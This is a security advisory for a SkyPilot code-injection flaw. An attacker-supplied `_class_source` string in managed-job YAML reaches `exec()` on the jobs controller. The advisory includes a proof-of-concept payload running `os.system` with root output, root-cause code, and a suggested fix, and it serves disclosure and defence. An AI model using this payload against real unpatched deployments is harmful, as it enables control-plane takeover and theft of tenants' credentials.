# GHSA-v39p-35qf-mwm4

*Canonical version: <https://sfwani.github.io/advisories/ghsa-v39p-35qf-mwm4/>*

**Remote code execution on the managed jobs controller via `_class_source` in Sky Batch format metadata**

| | |
|:--|:--|
| Advisory | [GHSA-v39p-35qf-mwm4](https://github.com/skypilot-org/skypilot/security/advisories/GHSA-v39p-35qf-mwm4) |
| CVE | not assigned |
| Severity | High (8.8) |
| CVSS vector | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| CWE | CWE-94 (Improper Control of Generation of Code), CWE-95 (Improper Neutralization of Directives in Dynamically Evaluated Code) |
| Published | 2026-12-21 |

### Affected versions

| Package | Ecosystem | Vulnerable | Fixed in |
|:--|:--|:--|:--|
| `skypilot` | pip | >= 0.12.2, < 0.14.2 | n/a |
| `skypilot-nightly` | pip | < 1.0.0.dev20261028 | n/a |

## Details

## Summary
A managed-job task carries a free-form `_metadata` object that is read verbatim from the submitted YAML. When `_metadata.batch_coordinator` is set, the jobs controller passes `_metadata.batch_input_format` to `InputReader.from_dict`, which calls `exec()` on an attacker-supplied `_class_source` string whenever the format is unknown. This runs arbitrary Python on the managed-jobs controller. In the default Helm deployment the controller runs in consolidation mode inside the API server pod, so this is code execution on the control-plane host; even with a separate controller it is a single server-wide controller shared by all users, so one user's code execution compromises every tenant's jobs, secrets and cloud credentials on it.

## Patches
Fixed in 0.14.2. Sky Batch accepts only input and output formats registered on the server. Custom formats embedded as source in a task are no longer supported (breaking change).

## Workarounds
Give API server accounts only to trusted users.

## Affected
Versions `>= 0.12.2, < 0.14.2`. Fixed in 0.14.2. `sky/batch/io_formats.py`.

## Steps to Reproduce

### Setup
```
docker run -d --name sky --user root -p 127.0.0.1:46580:46580 \
  <skypilot-api-server-image> \
  sh -c 'exec sky api start --deploy --enable-basic-auth --host 0.0.0.0 --foreground'
# create a lowest-privilege user-role account (admin step):
curl -su skypilot:skypilot -X POST http://127.0.0.1:46580/users/create \
  -H 'Content-Type: application/json' -d '{"username":"mallory","password":"mallorypass","role":"user"}'
```

### Attack
As `mallory` (role=user), submit a managed job whose task YAML contains:
```yaml
_metadata:
  batch_coordinator: true
  batch_input_format:
    format: not_a_real_format
    _class_source: |
      import os
      os.system("id > /tmp/pwned")
```
(submit via `sky jobs launch` against the server as mallory, or the equivalent `/jobs/launch` request body).

### Observed output (captured)
The injected payload ran on the controller process:
```
uid=0(root) gid=0(root) groups=0(root)      # in process: python3.12 -u -m sky.jobs.controller
```
Negative control: the same task with `format: json` and no `_class_source` wrote nothing.

## Root cause
`sky/batch/io_formats.py`, `InputReader.from_dict` (lines 83 to 88):
```python
fmt = d.get('format')
class_source = d.get('_class_source')
if class_source and fmt not in registry.INPUT_READER_REGISTRY:
    exec(  # pylint: disable=exec-used
        compile(class_source, '<custom_format>', 'exec'),
        {'__builtins__': __builtins__})
```
The same pattern repeats for the writer side (line 171). The reaching path is unsanitized end to end:
- `sky/utils/schemas.py:1343` declares `_metadata` as an unconstrained `{'type': 'object'}`.
- `sky/task.py:852` copies it straight into `task._metadata`; no server-side handler strips `batch_*` or `_class_source` (`sky/jobs/server/core.py` only sets a bookkeeping flag).
- `sky/jobs/controller.py:948` routes on `_metadata.batch_coordinator`; `:1256` passes `batch_input_format` through; `sky/batch/coordinator.py:259` calls `InputReader.from_dict`, and `_resolve_formats()` is the first statement in `run()` (coordinator.py:197 to 201), so the exec fires deterministically before any dataset, pool or credential is needed.

`/jobs/launch` is not in `_DEFAULT_USER_BLOCKLIST` (`sky/users/rbac.py`), so the lowest `user` role can submit. The default Helm chart hard-codes `--deploy` (`charts/skypilot/templates/_helpers.tpl:151`) and consolidation mode auto-enables on a fresh install (`sky/jobs/utils.py:307` to 321), placing the controller inside the API server pod.

## Impact
Arbitrary Python execution on the managed-jobs controller. In the default consolidation deployment this is the API server host (control-plane compromise, same blast radius as GHSA-x8p8-gv9p-p4mw). With a separate controller it is a single shared controller holding every tenant's job state, file mounts, secrets and cloud credentials.

## Suggested fix
Remove the `exec(_class_source)` capability entirely, or gate it behind a server-side allowlist that is never populated from client input. Custom input/output formats must be loaded from server-installed, registered classes, not from source code embedded in a submitted task. Strip `_class_source` and unknown `_metadata.batch_*` keys from client-submitted tasks.

## CVSS and CWE
`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` = 8.8 High. Scored for a deployment with per-user authentication, where any `user`-role account can reach it. Scope is Unchanged: the API server is already authorized to use its cloud and Kubernetes credentials, so taking it over does not cross into another authority (CVSS 3.1 User Guide, section 3.5, example 10).
CWE-94 (Code Injection); CWE-95 (Eval Injection).
